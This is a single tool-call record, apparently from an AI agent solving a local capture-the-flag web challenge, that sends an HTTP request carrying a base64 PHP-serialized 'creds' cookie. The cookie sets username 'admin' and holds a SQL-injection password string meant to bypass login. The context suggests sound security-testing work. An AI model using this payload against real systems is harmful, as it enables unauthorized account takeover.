# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用payload4的cookie验证admin绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if username=admin in creds cookie grants admin access or flag","directly_call_identifier":"follow_creds_payload4","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjEyOiInIE9SIDE9MS0tIC0iO30=","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"human_readable_thought":"用payload4的cookie验证admin绕过","next_movements":[{"content":"用payload#4返回的creds cookie(username=admin) GET index.php验证是否获得admin权限或flag","id":"follow_cookie_p4","op":"add"}],"server_name":"http://127.0.0.1:32797"}
```

